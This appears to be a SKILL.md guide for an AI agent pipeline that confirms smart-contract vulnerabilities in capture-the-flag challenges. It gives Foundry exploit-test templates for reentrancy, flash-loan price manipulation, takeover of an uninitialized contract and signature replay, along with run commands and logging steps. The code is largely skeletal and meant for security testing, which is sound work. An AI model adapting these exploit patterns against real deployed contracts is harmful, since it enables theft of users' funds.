# SKILL.md — Dynamic Analysis

## When to Use This Skill

Activate this skill in Phase 2b, after Skill 2 has produced `notes/static-findings.md`.
Use it whenever you need to:
- Verify that a static finding is actually triggerable at runtime
- Write a local Foundry test to confirm exploit behavior
- Iterate on exploit logic until the test passes
- Record test results as evidence for Skill 5 (FP/TP evaluation)

Do NOT broadcast transactions in this skill. On-chain execution happens in Phase 4.

---

## Prerequisites

Before starting, read:
- `notes/static-findings.md` — for the candidate list and path traces
- `notes/threat-model-scenarios.md` — for scenario context
- All relevant files in `source/` — for contract logic

---

## Step 1: Set Up the Foundry Test Environment

Navigate to the `poc/` directory and open `test/Solve.t.sol`.

### Base test structure

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";

// Import problem contracts
// Option A: copy source files into poc/src/ and import
// Option B: declare minimal interfaces inline
interface IChallenge {
    function isSolved() external view returns (bool);
}

contract SolveTest is Test {
    // ── state ──────────────────────────────────────────────────────────────
    IChallenge challenge;
    address attacker = makeAddr("attacker");

    // ── setup ──────────────────────────────────────────────────────────────
    function setUp() public {
        // Option A: fork the live RPC
        // vm.createSelectFork(vm.envString("RPC_URL"));
        // challenge = IChallenge(vm.envAddress("CONTRACT_ADDRESS"));

        // Option B: deploy locally from source
        // challenge = new Challenge();
        // vm.deal(address(challenge), 1 ether);
    }

    // ── exploit test ───────────────────────────────────────────────────────
    function testExploit() public {
        vm.startPrank(attacker);

        // TODO: exploit logic here

        vm.stopPrank();
        assertTrue(challenge.isSolved(), "challenge not solved");
    }
}
```

---

## Step 2: Choose Fork vs Local Deployment

### Local deployment (preferred for early iteration)
- Copy source contracts to `poc/src/`
- Deploy in `setUp()` using `new ContractName()`
- Faster iteration, no RPC dependency

```solidity
function setUp() public {
    Challenge c = new Challenge();
    vm.deal(address(c), 1 ether);      // fund the challenge
    challenge = IChallenge(address(c));
}
```

### Fork mode (use when local deployment is too complex)
- Requires `RPC_URL` and `CONTRACT_ADDRESS` in environment
- Captures real on-chain state (token balances, storage)
- Slower but more accurate

```solidity
function setUp() public {
    vm.createSelectFork(vm.envString("RPC_URL"));
    challenge = IChallenge(vm.envAddress("CONTRACT_ADDRESS"));
}
```

---

## Step 3: Implement Exploit Logic

### Common exploit patterns and their Foundry implementations

#### Reentrancy
```solidity
contract Attacker {
    IVault vault;
    uint256 attackCount;

    constructor(address _vault) { vault = IVault(_vault); }

    function attack() external payable {
        vault.deposit{value: msg.value}();
        vault.withdraw(msg.value);
    }

    receive() external payable {
        if (attackCount < 3 && address(vault).balance >= msg.value) {
            attackCount++;
            vault.withdraw(msg.value);
        }
    }
}

function testExploit() public {
    vm.startPrank(attacker);
    vm.deal(attacker, 1 ether);
    Attacker atk = new Attacker(address(vault));
    atk.attack{value: 1 ether}();
    vm.stopPrank();
    assertTrue(challenge.isSolved());
}
```

#### Flash loan manipulation
```solidity
function testExploit() public {
    // 1. Take flash loan (simulate with vm.deal for local tests)
    vm.deal(attacker, 100 ether);
    vm.startPrank(attacker);

    // 2. Manipulate oracle / pool
    pool.swap(100 ether, 0, ...);

    // 3. Execute exploit while price is skewed
    vault.withdraw(vault.totalAssets());

    // 4. Repay (in fork tests, must actually repay)
    vm.stopPrank();
    assertTrue(challenge.isSolved());
}
```

#### Uninitialized / takeover
```solidity
function testExploit() public {
    vm.startPrank(attacker);
    // Call initialize() before the intended owner
    target.initialize(attacker);
    // Now attacker is owner — drain
    target.withdrawAll(attacker);
    vm.stopPrank();
    assertTrue(challenge.isSolved());
}
```

#### Signature replay
```solidity
function testExploit() public {
    // Get a valid signed message (from challenge setup or replay)
    bytes32 hash = keccak256(abi.encodePacked(...));
    (uint8 v, bytes32 r, bytes32 s) = vm.sign(knownPrivateKey, hash);
    bytes memory sig = abi.encodePacked(r, s, v);

    vm.startPrank(attacker);
    // Replay signature with different parameters
    target.claimWithSig(largeAmount, sig);
    vm.stopPrank();
    assertTrue(challenge.isSolved());
}
```

---

## Step 4: Run Tests and Interpret Output

### Run commands

```bash
# Basic run
forge test --match-test testExploit -vvv

# With fork
forge test --match-test testExploit -vvvv --fork-url $RPC_URL

# With gas report
forge test --match-test testExploit -vvv --gas-report
```

### Reading `-vvv` output

```
[PASS] testExploit() (gas: 123456)
Traces:
  [123456] SolveTest::testExploit()
    ├─ [1000] Vault::deposit{value: 1000000000000000000}()
    │   └─ emit Deposit(user: attacker, amount: 1000000000000000000)
    ├─ [800] Vault::withdraw(1000000000000000000)
    │   ├─ [300] Attacker::receive{value: 1000000000000000000}()   ← callback
    │   │   └─ [200] Vault::withdraw(1000000000000000000)          ← reentrant
    │   └─ emit Withdraw(...)
    └─ [100] Challenge::isSolved() → true
```

### Common failure patterns and fixes

| Error | Likely cause | Fix |
|-------|-------------|-----|
| `Arithmetic over/underflow` | Balance underflows on second withdraw | Need to drain more carefully |
| `revert: not owner` | Access control blocking path | Wrong entry point — try a different one |
| `isSolved() returned false` | Exploit ran but wrong condition | Re-read `isSolved()` condition |
| `EvmError: OutOfGas` | Loop too deep or too many calls | Reduce attack iterations |
| `revert: ReentrancyGuard` | Reentrancy guard present | Look for read-only reentrancy or different path |

---

## Step 5: Iteration Protocol

Each failed attempt must be recorded before moving to the next hypothesis:

```
Attempt 1:
  Hypothesis: Direct reentrancy on withdraw()
  Result: FAIL — nonReentrant modifier blocks re-entry
  Evidence: forge output: "revert: ReentrancyGuard: reentrant call"
  Next: Try read-only reentrancy via balanceOf()

Attempt 2:
  Hypothesis: Read-only reentrancy — manipulate share price mid-callback
  Result: PASS
  Evidence: forge test output: [PASS] testExploit() (gas: 234567)
```

Record all attempts in `notes/dynamic-test-runs.md`.

---

## Step 6: Write `notes/dynamic-test-runs.md`

```markdown
## Test Run Log

| # | Test Name | Hypothesis | Result | Key Evidence |
|---|-----------|-----------|--------|--------------|
| 1 | testExploit_v1 | Direct reentrancy | FAIL | ReentrancyGuard hit at Vault.sol:L44 |
| 2 | testExploit_v2 | Read-only reentrancy | PASS | isSolved() = true, gas: 234567 |

## Attempt 1 — testExploit_v1

**Hypothesis**: Direct reentrancy on withdraw()
**Test file**: poc/test/Solve.t.sol (commit: v1)
**Command**: `forge test --match-test testExploit_v1 -vvv`
**Result**: FAIL

**Forge output (relevant excerpt)**:
```
[FAIL] testExploit_v1()
  └─ revert: ReentrancyGuard: reentrant call
```

**Interpretation**: The nonReentrant modifier prevents direct re-entry.
**Next hypothesis**: Explore read-only reentrancy path via external price oracle.

## Attempt 2 — testExploit_v2

**Hypothesis**: Read-only reentrancy — manipulate share price
**Result**: PASS

**Forge output**:
```
[PASS] testExploit_v2() (gas: 234567)
```

**Interpretation**: Share price calculation reads state mid-callback.
TP confirmed — proceed to Skill 5.
```

---

## Output Files

| File | Content |
|------|---------|
| `poc/test/Solve.t.sol` | Working exploit test |
| `notes/dynamic-test-runs.md` | All attempts, results, and interpretations |

---

## Quality Checks Before Finishing

- [ ] At least one test reaches `assertTrue(challenge.isSolved())`
- [ ] All failed attempts are recorded with specific failure reasons
- [ ] The passing test is clean and reproducible (`forge test` passes consistently)
- [ ] No hardcoded private keys or RPC URLs in test files
- [ ] `notes/dynamic-test-runs.md` documents every hypothesis iteration